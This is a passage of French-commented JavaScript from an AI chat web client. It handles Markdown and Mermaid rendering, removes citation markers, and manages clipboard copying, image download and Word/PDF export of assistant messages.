                    el.replaceWith(externalImagePlaceholder(src, String(el.getAttribute('alt') || '')));
                }
            }
        }
    });

    return template.innerHTML;
}

/**
 * Certains modèles encadrent du texte RÉDIGÉ dans un bloc ```markdown/```md —
 * parfois la réponse entière, parfois un passage au milieu (« Proposition de
 * texte : ```md … ``` Si vous voulez… ») : marked le rend alors en bloc de
 * code et l'utilisateur lit la source (tronquée, scroll horizontal) au lieu
 * de la mise en forme. On retire ces fences — et seulement eux.
 *
 * Conditions strictes, pour ne pas casser un bloc de code légitime :
 *  - le langage est explicitement markdown/md (un ``` sans langue reste du
 *    code : c'est le plus souvent une sortie console ou du texte brut voulu
 *    tel quel ; ```text est justement l'échappatoire que la consigne serveur
 *    — capabilityGuardrails — laisse au modèle pour montrer de la syntaxe
 *    Markdown BRUTE) ;
 *  - parcours LIGNE À LIGNE avec état : un « ```md » apparaissant À
 *    L'INTÉRIEUR d'un bloc de code d'une autre langue n'est jamais pris pour
 *    une ouverture (une regex globale s'y ferait piéger), et une ligne
 *    « ```lang » dans un bloc ouvert n'est pas une fermeture (CommonMark :
 *    la fermeture ne porte pas de langue).
 * Le fence de fermeture est optionnel : pendant le streaming il n'est pas
 * encore arrivé, et on veut déjà un rendu correct au fil de l'eau.
 */
function unwrapMarkdownFences(text) {
    if (typeof text !== 'string' || !/```[ \t]*(?:markdown|md)/i.test(text)) return text;
    const lines = text.split('\n');
    const out = [];
    let inMd = false;    // dans un fence md/markdown : contenu recopié, fences retirés
    let inOther = false; // dans un bloc de code d'une autre langue : tout recopié tel quel
    let openLen = 3;     // longueur du fence qui a ouvert le bloc « autre » en cours
    for (const line of lines) {
        // Ligne de fence : au moins trois accents graves, un langage éventuel,
        // puis d'éventuels attributs (```csv fichier="x.xlsx"). Sans ces
        // derniers dans le motif, la ligne d'ouverture d'un FICHIER n'était pas
        // reconnue comme un fence, et sa fermeture passait pour une ouverture :
        // tout le suivi des blocs se décalait d'un cran.
        const fence = line.match(/^[ \t]{0,3}(`{3,})[ \t]*([^\s`]*)([^`]*?)[ \t]*\r?$/);
        if (!fence) { out.push(line); continue; }
        const len = fence[1].length;
        const lang = fence[2].toLowerCase();
        const bare = lang === '' && fence[3].trim() === '';
        if (inMd) { inMd = false; continue; }           // fermeture du fence md → retirée
        if (inOther) {
            // Vraie fermeture : sans langue, et au moins aussi longue que
            // l'ouverture (un fichier ouvert par ```` contient des ``` internes).
            if (bare && len >= openLen) inOther = false;
            out.push(line);                             // « ```md » interne = contenu, recopié
            continue;
        }
        // Un fichier DÉCLARÉ en Markdown (```markdown fichier="courrier.docx")
        // n'est pas du texte à déballer : c'est une carte à télécharger.
        const declared = !!(window.MiaFiles && window.MiaFiles.parseInfo((fence[2] + ' ' + fence[3]).trim()).name);
        if ((lang === 'md' || lang === 'markdown') && !declared) { inMd = true; continue; } // ouverture md → retirée
        inOther = true;                                 // ouverture d'un bloc d'une autre langue
        openLen = len;
        out.push(line);
    }
    return out.join('\n');
}

// Retire les marqueurs de citation ChatGPT (OpenAI Responses API + recherche
// web) : séquences délimitées par les caractères de zone privée U+E200…U+E201
// (contenu « cite␟turn0search0 »). Non interprétés, ils s'affichent en clair
// « citeturn0search0 ». Opère sur le texte complet → gère un marqueur coupé
// entre deux deltas de streaming, et nettoie les messages déjà stockés au
// rechargement. Miroir serveur : ChatController::stripCitationMarkers().
function stripChatgptCitationMarkers(text) {
    if (typeof text !== 'string' || !/[\uE200-\uE206]/.test(text)) return text;
    // Marqueur complet U+E200 … U+E201, puis nettoyage des contrôles
    // résiduels (marqueur tronqué). Plage étroite (E200–E206) pour ne pas
    // toucher d'autres glyphes de zone privée éventuels.
    return text.replace(/\uE200[\s\S]*?\uE201/g, '').replace(/[\uE200-\uE206]/g, '');
}

function renderMarkdown(text, options = {}) {
    if (typeof marked === 'undefined') return escHtml(text);
    marked.setOptions({ breaks: true, gfm: true });
    // Document livré en fichier et contenant lui-même un bloc de code : ses
    // délimiteurs sont rééquilibrés AVANT toute lecture (generated-files.js),
    // sinon le bloc intérieur refermerait le fichier à sa place.
    if (window.MiaFiles) text = window.MiaFiles.balanceFences(text);
    const raw = marked.parse(unwrapMarkdownFences(stripChatgptCitationMarkers(text)));
    let html = sanitizeRenderedMarkdownHtml(raw);
    if (options.withCodeActions === false) {
        return formatNumericCitationLinks(html);
    }
    // Ajoute l'en-tête de bloc de code : « Télécharger » (quand le langage a un
    // format de fichier — generated-files.js) et « Copier ».
    html = html.replace(/<pre><code(?: class="language-(\w+)")?>/g, (_, lang) => {
        const label = lang || 'code';
        const download = window.MiaFiles ? window.MiaFiles.codeDownloadHtml(lang || '') : '';
        return `<pre><div class="code-block-header"><span>${escHtml(label)}</span><span class="code-block-actions">${download}`
             + `<button class="btn-copy-code"><svg width="12" height="12" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="9" y="9" width="13" height="13" rx="2"/><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"/></svg>${t('Copier')}</button></span></div><code${lang ? ` class="language-${lang}"` : ''}>`;
    });
    return formatNumericCitationLinks(html);
}

/**
 * Rendu final d'une réponse de l'assistant : le Markdown, puis la pastille
 * des sources web quand le texte finit par le bloc « Sources: » du serveur
 * ou que la réponse en porte (web-sources.js). Utilisé aux quatre rendus
 * finaux — relevé d'une tâche, historique, fin d'écriture, chargement de la
 * page. Pendant l'écriture, le bloc s'affiche en liste : il devient la
 * pastille à la fin.
 */
function renderAssistantMarkdown(raw, web) {
    return window.MiaWebSources
        ? window.MiaWebSources.renderBody(raw, web, renderMarkdown)
        : renderMarkdown(raw);
}

/** Sources web posées sur un .msg-content (data-web) ; null si absentes ou illisibles. */
function webOfContent(contentEl) {
    const raw = contentEl?.dataset?.web || '';
    if (!raw) return null;
    try {
        const web = JSON.parse(raw);
        return web && typeof web === 'object' && !Array.isArray(web) ? web : null;
    } catch (_) {
        return null;
    }
}

function formatNumericCitationLinks(html) {
    if (!html) return html;
    const container = document.createElement('div');
    container.innerHTML = html;

    container.querySelectorAll('a').forEach(a => {
        if (a.closest('pre, code')) return;
        const label = (a.textContent || '').trim();
        const match = label.match(/^\[?([1-9]\d?)\]?$/);
        if (!match) return;

        const idx = match[1];
        a.classList.add('citation-link');
        a.dataset.citationIndex = idx;
        a.textContent = '';

        const sup = document.createElement('sup');
        sup.textContent = idx;
        a.appendChild(sup);

        if (!a.getAttribute('aria-label')) {
            a.setAttribute('aria-label', t('Source {n}', { n: idx }));
        }
    });

    return container.innerHTML;
}

/**
 * Termine les fichiers et images d'une réponse COMPLÈTE : aperçu et compteurs
 * des cartes de fichier, bouton de téléchargement sur les images
 * (generated-files.js). À appeler après chaque rendu FINAL — jamais pendant
 * l'écriture, où le rendu est refait à chaque fragment. `.md-render` est passé
 * tel quel : c'est lui que le rendu vient de remplir.
 */
function hydrateGeneratedFiles(mdEl) {
    if (mdEl && window.MiaFiles) window.MiaFiles.hydrate(mdEl);
    // Suggestions de Google (Gemini) : posées dans leur iframe isolée.
    if (mdEl) window.MiaWebSources?.hydrate(mdEl);
}

function initCodeCopyBtns(container) {
    container.querySelectorAll('.btn-copy-code').forEach(btn => {
        btn.addEventListener('click', () => {
            const code = btn.closest('pre').querySelector('code').textContent;
            navigator.clipboard.writeText(code).then(() => {
                btn.textContent = t('✓ Copié');
                btn.classList.add('copied');
                setTimeout(() => { btn.innerHTML = '<svg width="12" height="12" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="9" y="9" width="13" height="13" rx="2"/><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"/></svg>Copier'; btn.classList.remove('copied'); }, 2000);
            });
        });
    });
}

// ---- Mermaid (schémas) ----
let __mermaidReady = false;
let __mermaidSeq = 0;

// ---- Charte graphique des schémas Mermaid ----
// Les couleurs sont dérivées de la charte MIA : couleur primaire (--accent,
// choisie par l'admin dans les paramètres) + thème global dark/light
// (data-theme sur <html> : celui de l'utilisateur, Réglages → Affichage,
// sinon celui de l'instance). Thème et accent se règlent sur une autre page :
// le changement passe par un rechargement, aucune ré-initialisation à chaud.
// Seul le thème « Automatique » peut basculer en pleine page (l'appareil passe
// en mode sombre) : les schémas déjà rendus gardent alors leurs couleurs
// jusqu'au rendu suivant.
function mermaidHexMix(hexA, hexB, ratioA) {
    // Équivalent JS de color-mix(in srgb, A <ratio>%, B) — Mermaid exige des
    // couleurs résolues, pas de fonctions CSS.
    const toRgb = h => [1, 3, 5].map(i => parseInt(h.slice(i, i + 2), 16));
    const a = toRgb(hexA), b = toRgb(hexB);
    const mixed = a.map((v, i) => Math.round(v * ratioA + b[i] * (1 - ratioA)));
    return '#' + mixed.map(v => v.toString(16).padStart(2, '0')).join('');
}

function mermaidReadableTextOn(hex) {
    // Texte lisible sur un fond donné (luminance relative simplifiée).
    const [r, g, b] = [1, 3, 5].map(i => parseInt(hex.slice(i, i + 2), 16));
    return (0.299 * r + 0.587 * g + 0.114 * b) > 150 ? '#1a1a1a' : '#ffffff';
}

function mermaidThemeVariables() {
    const styles = getComputedStyle(document.documentElement);
    const cssVar = (name, fallback) => {
        const v = styles.getPropertyValue(name).trim();
        return /^#[0-9a-fA-F]{6}$/.test(v) ? v.toLowerCase() : fallback;
    };
    const isLight = document.documentElement.dataset.theme === 'light';
    const accent  = cssVar('--accent', '#10a37f');
    const surface = cssVar('--bg-surface', isLight ? '#ffffff' : '#2f2f2f');
    const text    = cssVar('--text', isLight ? '#1a1a1a' : '#ececec');
    const muted   = cssVar('--text-muted', isLight ? '#6b7280' : '#8e8ea0');
    const border  = cssVar('--border', isLight ? '#d1d5db' : '#3d3d3d');

    // Nœuds : teinte de l'accent sur la surface (plus marquée en light où le
    // blanc délave, plus douce en dark où l'accent sature vite).
    const primary   = mermaidHexMix(accent, surface, isLight ? 0.16 : 0.28);
    const secondary = mermaidHexMix(accent, surface, isLight ? 0.08 : 0.14);
    const tertiary  = mermaidHexMix(border, surface, 0.35);

    return {
        darkMode: !isLight,
        background: surface,
        fontFamily: 'inherit',
        // Nœuds principaux / secondaires / tertiaires
        primaryColor: primary,
        primaryTextColor: mermaidReadableTextOn(primary),
        primaryBorderColor: accent,
        secondaryColor: secondary,
        secondaryBorderColor: mermaidHexMix(accent, border, 0.5),
        tertiaryColor: tertiary,
        tertiaryBorderColor: border,
        // Traits, flèches, libellés
        lineColor: muted,
        textColor: text,
        edgeLabelBackground: surface,
        // Regroupements (subgraph / cluster)
        clusterBkg: mermaidHexMix(accent, surface, isLight ? 0.05 : 0.08),
        clusterBorder: border,
        titleColor: text,
        // Notes (sequence) : teinte douce de l'accent plutôt que le jaune Mermaid
        noteBkgColor: secondary,
        noteTextColor: text,
        noteBorderColor: mermaidHexMix(accent, border, 0.5),
        // Diagramme de séquence
        actorBkg: primary,
        actorTextColor: mermaidReadableTextOn(primary),
        actorBorder: accent,
        activationBkgColor: secondary,
        activationBorderColor: accent,
        sequenceNumberColor: mermaidReadableTextOn(accent),
        // Camembert : déclinaisons de l'accent (du plein vers le pâle)
        pie1: accent,
        pie2: mermaidHexMix(accent, surface, 0.75),
        pie3: mermaidHexMix(accent, surface, 0.55),
        pie4: mermaidHexMix(accent, surface, 0.40),
        pie5: mermaidHexMix(accent, surface, 0.28),
        pie6: mermaidHexMix(accent, surface, 0.18),
        pieTitleTextColor: text,
        pieSectionTextColor: text,
        pieLegendTextColor: text,
        pieStrokeColor: surface,
        pieOuterStrokeColor: border,
    };
}

function ensureMermaidReady() {
    if (typeof mermaid === 'undefined') return false;
    if (!__mermaidReady) {
        try {
            mermaid.initialize({
                startOnLoad: false,
                theme: 'base',
                themeVariables: mermaidThemeVariables(),
                securityLevel: 'strict',
                fontFamily: 'inherit',
                flowchart: { htmlLabels: false, useMaxWidth: true }
            });
        } catch (_) { return false; }
        __mermaidReady = true;
    }
    return true;
}

function mermaidToolbarHtml() {
    return '<div class="mermaid-actions">'
        + '<button type="button" class="btn-mermaid-dl btn-mermaid-png" title="Télécharger en PNG">PNG</button>'
        + '<button type="button" class="btn-mermaid-dl btn-mermaid-svg" title="Télécharger en SVG">SVG</button>'
        + '</div>';
}

// Transforme les blocs ```mermaid en diagrammes rendus. Appelé après le rendu FINAL
// uniquement (jamais en streaming : la source incomplète casserait le parseur Mermaid).
async function renderMermaidBlocks(container) {
    if (!container || !ensureMermaidReady()) return;
    const codes = container.querySelectorAll('code.language-mermaid');
    for (const code of codes) {
        const host = code.closest('pre') || code;
        if (host.dataset && host.dataset.mermaidDone) continue;
        const src = (code.textContent || '').trim();
        if (!src) continue;
        if (host.dataset) host.dataset.mermaidDone = '1';
        const id = 'mmd-' + (++__mermaidSeq);
        try {
            const { svg } = await mermaid.render(id, src);
            const fig = document.createElement('div');
            fig.className = 'mermaid-diagram';
            fig.innerHTML = '<div class="mermaid-svg">' + svg + '</div>' + mermaidToolbarHtml();
            host.replaceWith(fig);
        } catch (err) {
            document.getElementById(id)?.remove();
            if (!host.nextElementSibling || !host.nextElementSibling.classList.contains('mermaid-error')) {
                const note = document.createElement('div');
                note.className = 'mermaid-error';
                note.textContent = t('Schéma non rendu (syntaxe Mermaid invalide).');
                host.insertAdjacentElement('afterend', note);
            }
        }
    }
}

function mermaidIntrinsicSize(svg) {
    const vb = svg.viewBox && svg.viewBox.baseVal;
    let w = vb && vb.width ? vb.width : 0;
    let h = vb && vb.height ? vb.height : 0;
    if (!w || !h) {
        const r = svg.getBoundingClientRect();
        w = r.width || 800;
        h = r.height || 600;
    }
    return { w, h };
}

function mermaidExportBackground(fig) {
    // Fond du conteneur (suit le thème dark/light) : embarqué dans les exports
    // pour qu'un schéma sombre reste lisible hors de l'app (viewer blanc).
    const bg = fig ? getComputedStyle(fig).backgroundColor : '';
    return bg && bg !== 'transparent' && !/rgba\(.*,\s*0\)/.test(bg) ? bg : '#ffffff';
}

function serializeMermaidSvg(svg, size, background) {
    const clone = svg.cloneNode(true);
    if (size && size.w && size.h) {
        clone.setAttribute('width', String(size.w));
        clone.setAttribute('height', String(size.h));
    }
    clone.style.maxWidth = 'none';
    clone.setAttribute('xmlns', 'http://www.w3.org/2000/svg');
    if (background) {
        const rect = document.createElementNS('http://www.w3.org/2000/svg', 'rect');
        rect.setAttribute('x', '-5%');
        rect.setAttribute('y', '-5%');
        rect.setAttribute('width', '110%');
        rect.setAttribute('height', '110%');
        rect.setAttribute('fill', background);
        clone.insertBefore(rect, clone.firstChild);
    }
    return new XMLSerializer().serializeToString(clone);
}

function triggerBlobDownload(blob, filename) {
    // App mobile : a.download est inopérant en WKWebView → feuille de partage
    // native (native-bridge.js). No-op hors app.
    if (window.NativeBridge?.saveAndShare) {
        window.NativeBridge.saveAndShare(blob, filename);
        return;
    }
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = filename;
    a.style.display = 'none';
    document.body.appendChild(a);
    a.click();
    a.remove();
    // Délai large : révoquer trop tôt interrompt l'enregistrement d'un gros
    // fichier sur certains navigateurs.
    setTimeout(() => URL.revokeObjectURL(url), 8000);
}

function downloadMermaidSvg(fig) {
    const svg = fig.querySelector('svg');
    if (!svg) return;
    const xml = serializeMermaidSvg(svg, mermaidIntrinsicSize(svg), mermaidExportBackground(fig));
    const blob = new Blob(['<?xml version="1.0" encoding="UTF-8"?>\n' + xml], { type: 'image/svg+xml;charset=utf-8' });
    triggerBlobDownload(blob, 'schema.svg');
}

function downloadMermaidPng(fig) {
    const svg = fig.querySelector('svg');
    if (!svg) return;
    const size = mermaidIntrinsicSize(svg);
    const background = mermaidExportBackground(fig);
    const xml = serializeMermaidSvg(svg, size, background);
    const url = 'data:image/svg+xml;charset=utf-8,' + encodeURIComponent(xml);
    const img = new Image();
    img.onload = () => {
        const scale = 2;
        const canvas = document.createElement('canvas');
        canvas.width = Math.max(1, Math.round(size.w * scale));
        canvas.height = Math.max(1, Math.round(size.h * scale));
        const ctx = canvas.getContext('2d');
        ctx.fillStyle = background;
        ctx.fillRect(0, 0, canvas.width, canvas.height);
        ctx.drawImage(img, 0, 0, canvas.width, canvas.height);
        canvas.toBlob((b) => { if (b) triggerBlobDownload(b, 'schema.png'); }, 'image/png');
    };
    img.onerror = () => alert(t('Échec de la conversion PNG du schéma.'));
    img.src = url;
}

document.getElementById('chatMessages')?.addEventListener('click', (e) => {
    const pngBtn = e.target.closest('.btn-mermaid-png');
    const svgBtn = e.target.closest('.btn-mermaid-svg');
    if (!pngBtn && !svgBtn) return;
    const fig = (pngBtn || svgBtn).closest('.mermaid-diagram');
    if (!fig) return;
    if (pngBtn) downloadMermaidPng(fig);
    else downloadMermaidSvg(fig);
});

/**
 * Neutralise fonds et couleurs d'un fragment destiné au presse-papiers, et
 * retire ce qui n'est pas du contenu (en-têtes de blocs de code, barre
 * d'actions, trace des actions). SOURCE UNIQUE partagée par le bouton
 * « Copier » et par la copie native (sélection + Ctrl+C) : deux règles
 * divergentes donneraient deux collages différents pour le même texte.
 *
 * Le texte est forcé en noir : collé dans Word ou Gmail, le blanc du thème
 * sombre serait invisible.
 */
/**
 * Une copie ou un export n'embarque JAMAIS une ressource d'un autre site :
 * collée dans un logiciel de messagerie ou rendue par l'export PDF (côté
 * serveur), elle serait chargée sans que personne l'ait décidé. Image externe,
 * affichée ou non (bouton « Afficher » compris) → lien vers son adresse.
 */
function externalImagesToLinks(wrapper) {
    wrapper.querySelectorAll('.ext-img, img').forEach(el => {
        const placeholder = el.classList.contains('ext-img');
        const src = placeholder ? (el.dataset.src || '') : (el.getAttribute('src') || '');
        if (!placeholder && isSameOriginResource(src)) return;
        if (!src) { el.remove(); return; }
        const link = document.createElement('a');
        link.href = src;
        link.append(document.createTextNode(((placeholder ? el.dataset.alt : el.getAttribute('alt')) || '').trim() || src));
        el.replaceWith(link);
    });
}

function neutralizeClipboardStyles(wrapper) {
    // Pastille des sources web : redevient la liste d'origine (titres et
    // liens) ; le bloc de Google n'est jamais copié — web-sources.js.
    window.MiaWebSources?.flattenForExport(wrapper);
    // Fiche illustrée : « Titre — sous-titre », ses faits, « Source : adresse »,
    // sans image (web-fiche.js).
    window.MiaWebFiche?.flattenForExport(wrapper);
    // Cartes de fichier et boutons d'image : remplacés par leur contenu
    // (nom du fichier + aperçu) avant tout le reste — generated-files.js.
    window.MiaFiles?.flattenForExport(wrapper);
    // Cartes de choix : la question et la liste des options (choice-buttons.js).
    window.MiaChoices?.flattenForExport(wrapper);
    externalImagesToLinks(wrapper);

    wrapper.querySelectorAll('.stream-cursor, .stream-phase, .btn-copy-code, .code-block-header, .msg-tables, .msg-actions, .msg-trace, .memq-card, .memq-done, .msg-error-actions, .msg-error-contacts')
        .forEach(el => el.remove());
    // Cases « Embarquer » posées sous une question : de l'interface, pas du contenu.
    wrapper.querySelectorAll('.file-refs.is-offer').forEach(el => el.remove());

    wrapper.style.color = '#000000';
    wrapper.style.background = 'transparent';
    wrapper.style.backgroundColor = 'transparent';

    wrapper.querySelectorAll('*').forEach(el => {
        if (!(el instanceof HTMLElement)) return;
        el.style.background = 'transparent';
        el.style.backgroundColor = 'transparent';
        if (el.tagName !== 'A') {
            el.style.color = 'inherit';
        }
    });

    return wrapper;
}

function buildAssistantClipboardPayload(copyBtn) {
    const msgBody = copyBtn?.closest('.msg-body');
    const contentEl = msgBody?.querySelector('.msg-content');
    const mdEl = contentEl?.querySelector('.md-render');
    const raw = contentEl?.dataset?.raw || '';
    // Blocs de choix : la question et la liste des options, pas la syntaxe ;
    // fiche illustrée : son titre, ses faits et sa source, en texte.
    const plainSource = raw ? (window.MiaChoices ? window.MiaChoices.toPlainText(raw) : raw) : (mdEl?.textContent || '');
    const plainText = (raw && window.MiaWebFiche ? window.MiaWebFiche.toPlainText(plainSource) : plainSource).trim();

    if (!mdEl) {
        return { html: '', plainText };
    }

    const wrapper = document.createElement('div');
    wrapper.appendChild(mdEl.cloneNode(true));
    neutralizeClipboardStyles(wrapper);

    return { html: wrapper.outerHTML, plainText };
}

/**
 * Copie NATIVE (sélection à la souris + Ctrl+C) dans le fil de conversation.
 *
 * Le navigateur sérialise alors les styles CALCULÉS des ancêtres de la
 * sélection dans le flavor `text/html` — dont le `background-color` de la page
 * (`--bg`, gris clair en thème clair). Le texte collé arrivait donc sur un
 * fond gris dans Word, Gmail ou Docs, sans qu'aucun fond ne soit posé sur la
 * bulle elle-même : rien à corriger en CSS, c'est le presse-papiers qu'il faut
 * réécrire.
 *
 * On reconstruit donc le fragment nous-mêmes : markup sémantique conservé
 * (titres, listes, tableaux, gras, liens), fonds et couleurs neutralisés —
 * exactement ce que produit le bouton « Copier ».
 */
function cloneSelectionForClipboard(range) {
    let inner = document.createElement('div');
    inner.appendChild(range.cloneContents());

    let ancestor = range.commonAncestorContainer;
    if (ancestor && ancestor.nodeType !== Node.ELEMENT_NODE) ancestor = ancestor.parentElement;

    // `cloneContents()` s'arrête au plus petit ancêtre commun : un <li> collé
    // sans son <ul>, ou un <td> sans sa <table>, perdrait sa mise en forme.
    // On ré-enveloppe donc dans des clones VIDES des ancêtres, jusqu'au corps
    // du message.
    for (let el = ancestor; el && el !== document.body; el = el.parentElement) {
        if (el.classList?.contains('msg-content')) break;
        const shell = el.cloneNode(false);
        while (inner.firstChild) shell.appendChild(inner.firstChild);
        inner.appendChild(shell);
    }

    return neutralizeClipboardStyles(inner);
}

document.addEventListener('copy', (e) => {
    const container = document.getElementById('chatMessages');
    if (!container || !e.clipboardData) return;

    const sel = window.getSelection();
    if (!sel || sel.isCollapsed || sel.rangeCount === 0) return;

    const range = sel.getRangeAt(0);
    if (!container.contains(range.startContainer) || !container.contains(range.endContainer)) return;

    const plainText = sel.toString();
    if (!plainText.trim()) return;

    let html = '';
    try {
        html = cloneSelectionForClipboard(range).innerHTML;
    } catch (_err) {
        return; // en cas de pépin, on laisse le navigateur faire sa copie habituelle
    }
    if (!html) return;

    e.clipboardData.setData('text/html', `<div style="background:transparent;color:#000000">${html}</div>`);
    e.clipboardData.setData('text/plain', plainText);
    e.preventDefault();
});

async function copyAssistantMessage(copyBtn) {
    const msgBody = copyBtn?.closest('.msg-body');
    const contentEl = msgBody?.querySelector('.msg-content');
    const rawText = contentEl?.dataset?.raw || '';

    // Cas message image-only (outil "Imagine") : on copie l'image elle-même.
    if (isImageOnlyText(rawText) && navigator.clipboard?.write && typeof ClipboardItem !== 'undefined') {
        const url = extractImageUrlFromText(rawText);
        if (url) {
            try {
                const blob = await fetchImageAsPngBlob(url);
                if (blob) {
                    await navigator.clipboard.write([
                        new ClipboardItem({ [blob.type]: blob }),
                    ]);
                    return true;
                }
            } catch (err) {
                /* fallback texte ci-dessous */
            }
        }
    }

    const payload = buildAssistantClipboardPayload(copyBtn);
    if (!payload.html && !payload.plainText) return false;

    if (payload.html && navigator.clipboard?.write && typeof ClipboardItem !== 'undefined') {
        const item = new ClipboardItem({
            'text/html': new Blob([payload.html], { type: 'text/html' }),
            'text/plain': new Blob([payload.plainText || ''], { type: 'text/plain' }),
        });
        await navigator.clipboard.write([item]);
        return true;
    }

    if (navigator.clipboard?.writeText) {
        await navigator.clipboard.writeText(payload.plainText || '');
        return true;
    }

    return false;
}

/**
 * Récupère une image depuis une URL et la renvoie en Blob PNG (la plupart des
 * navigateurs n'acceptent que `image/png` côté ClipboardItem). Re-encode via
 * canvas si le format source diffère.
 */
async function fetchImageAsPngBlob(url) {
    const res = await fetch(url, { mode: 'cors' });
    if (!res.ok) throw new Error('HTTP ' + res.status);
    const srcBlob = await res.blob();
    if (srcBlob.type === 'image/png') return srcBlob;

    return await new Promise((resolve, reject) => {
        const img = new Image();
        img.crossOrigin = 'anonymous';
        img.onload = () => {
            const canvas = document.createElement('canvas');
            canvas.width  = img.naturalWidth;
            canvas.height = img.naturalHeight;
            const ctx = canvas.getContext('2d');
            ctx.drawImage(img, 0, 0);
            canvas.toBlob(b => b ? resolve(b) : reject(new Error('toBlob a échoué')), 'image/png');
        };
        img.onerror = () => reject(new Error(t('Chargement image impossible')));
        img.src = URL.createObjectURL(srcBlob);
    });
}

/** Télécharge l'image d'un message image-only sur l'ordinateur. */
async function saveAssistantImage(saveBtn) {
    const msgBody = saveBtn?.closest('.msg-body');
    const contentEl = msgBody?.querySelector('.msg-content');
    const rawText = contentEl?.dataset?.raw || '';
    const url = extractImageUrlFromText(rawText);
    if (!url) {
        showToast(t('Image introuvable.'), 'error');
        return;
    }
    const originalLabel = saveBtn.innerHTML;
    saveBtn.disabled = true;
    try {
        // Même téléchargement que le bouton posé sur l'image
        // (generated-files.js) : un seul chemin, nom de fichier identique,
        // et la même issue quand l'image refuse d'être lue par le script.
        if (window.MiaFiles) {
            const saved = await window.MiaFiles.downloadImage(url);
            if (!saved) { saveBtn.innerHTML = originalLabel; saveBtn.disabled = false; return; }
        } else {
            const res = await fetch(url, { mode: 'cors' });
            if (!res.ok) throw new Error('HTTP ' + res.status);
            const blob = await res.blob();
            const ext = (blob.type.split('/')[1] || 'png').split('+')[0];
            downloadBlobAsFile(blob, 'image-' + Date.now() + '.' + ext);
        }
        saveBtn.innerHTML = `<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><polyline points="20 6 9 17 4 12"/></svg>Téléchargé`;
        setTimeout(() => { saveBtn.innerHTML = originalLabel; saveBtn.disabled = false; }, 2000);
    } catch (err) {
        showToast(t('Téléchargement impossible.'), 'error');
        saveBtn.innerHTML = originalLabel;
        saveBtn.disabled = false;
    }
}

function resolveMessageIdFromActionButton(btn) {
    const messageEl = btn?.closest('.message');
    if (!messageEl) return '';
    const byMessage = String(messageEl.dataset.messageId || '').trim();
    if (byMessage) return byMessage;
    const byContent = String(messageEl.querySelector('.msg-content')?.dataset?.messageId || '').trim();
    return byContent;
}

function parseFilenameFromContentDisposition(headerValue) {
    if (!headerValue) return '';
    const utf8Match = headerValue.match(/filename\*=UTF-8''([^;]+)/i);
    if (utf8Match?.[1]) {
        try { return decodeURIComponent(utf8Match[1]); } catch (_err) { return utf8Match[1]; }
    }
    const simpleMatch = headerValue.match(/filename=\"?([^\";]+)\"?/i);
    return simpleMatch?.[1] || '';
}

// Un seul chemin d'enregistrement : triggerBlobDownload, qui passe par la
// feuille de partage dans l'application mobile (a.download y est inopérant).
function downloadBlobAsFile(blob, filename) {
    triggerBlobDownload(blob, filename || 'export.pdf');
}

async function exportAssistantMessageDocx(exportBtn) {
    const messageId = resolveMessageIdFromActionButton(exportBtn);
    if (!messageId) {
        showToast(t('Export Word impossible: identifiant message introuvable.'), 'error');
        return;
    }

    const originalHtml = exportBtn.innerHTML;
    exportBtn.disabled = true;
    exportBtn.innerHTML = `<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M12 2v4"/><path d="M12 18v4"/><path d="M4.93 4.93l2.83 2.83"/><path d="M16.24 16.24l2.83 2.83"/><path d="M2 12h4"/><path d="M18 12h4"/><path d="M4.93 19.07l2.83-2.83"/><path d="M16.24 7.76l2.83-2.83"/></svg>Export...`;

    try {
        const payload = buildAssistantClipboardPayload(exportBtn);
        let htmlForDocx = payload.html || '';
        if (!htmlForDocx && payload.plainText) {
            const fallbackText = escHtml(payload.plainText).replace(/\n/g, '<br>');
            htmlForDocx = `<div>${fallbackText}</div>`;
        }
        if (!htmlForDocx) {
            // Cas pages HTML générées : on récupère le HTML complet côté serveur.
            try {
                const richRes = await fetchWithSessionGuard(`/chat/message/${encodeURIComponent(messageId)}/html`, {
                    headers: { 'X-CSRF-Token': csrfToken, 'Accept': 'application/json' },
                });
                if (richRes.ok) {
                    const richData = await richRes.json().catch(() => ({}));
                    if (typeof richData?.html === 'string' && richData.html.trim()) {
                        htmlForDocx = richData.html;
                    }
                }
            } catch (err) {
                if (err instanceof Error && err.message === 'SESSION_EXPIRED') throw err;
            }
        }

        const res = await fetchWithSessionGuard(`/chat/message/${encodeURIComponent(messageId)}/docx`, {
            method: 'POST',
            headers: {
                'X-CSRF-Token': csrfToken,
                'Content-Type': 'application/json',
                'Accept': 'application/vnd.openxmlformats-officedocument.wordprocessingml.document',
            },
            body: JSON.stringify({ html: htmlForDocx }),
        });

        if (!res.ok) {
            const data = await res.json().catch(() => ({}));
            throw new Error(data.error || `HTTP ${res.status}`);
        }

        const blob = await res.blob();
        const filename = parseFilenameFromContentDisposition(res.headers.get('Content-Disposition'))
            || `message-${messageId}.docx`;
        downloadBlobAsFile(blob, filename);
    } catch (err) {
        if (err instanceof Error && err.message === 'SESSION_EXPIRED') return;
        showToast(t('Export Word impossible.'), 'error');
    } finally {
        exportBtn.disabled = false;
        exportBtn.innerHTML = originalHtml;
    }
}

async function exportAssistantMessagePdf(exportBtn) {
    const messageId = resolveMessageIdFromActionButton(exportBtn);
    if (!messageId) {
        showToast(t('Export PDF impossible: identifiant message introuvable.'), 'error');
        return;
    }

    const originalHtml = exportBtn.innerHTML;
    exportBtn.disabled = true;
    exportBtn.innerHTML = `<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M12 2v4"/><path d="M12 18v4"/><path d="M4.93 4.93l2.83 2.83"/><path d="M16.24 16.24l2.83 2.83"/><path d="M2 12h4"/><path d="M18 12h4"/><path d="M4.93 19.07l2.83-2.83"/><path d="M16.24 7.76l2.83-2.83"/></svg>Export...`;

    try {
        const payload = buildAssistantClipboardPayload(exportBtn);
        let htmlForPdf = payload.html || '';
        if (!htmlForPdf && payload.plainText) {
            const fallbackText = escHtml(payload.plainText).replace(/\n/g, '<br>');
            htmlForPdf = `<div style="color:#000;background:transparent;background-color:transparent">${fallbackText}</div>`;
        }
        if (!htmlForPdf) {
            try {
